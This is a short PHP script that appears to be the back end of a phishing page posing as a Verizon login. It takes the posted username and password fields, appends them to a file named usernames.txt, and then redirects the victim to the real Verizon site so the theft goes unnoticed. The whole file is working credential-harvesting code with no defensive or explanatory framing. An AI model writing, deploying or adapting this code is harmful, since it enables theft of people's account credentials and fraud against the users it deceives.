<?php

file_put_contents("usernames.txt", "Account: " . $_POST['IDToken1'] . " Pass: " . $_POST['IDToken2'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: http://www.verizon.com ');
exit();
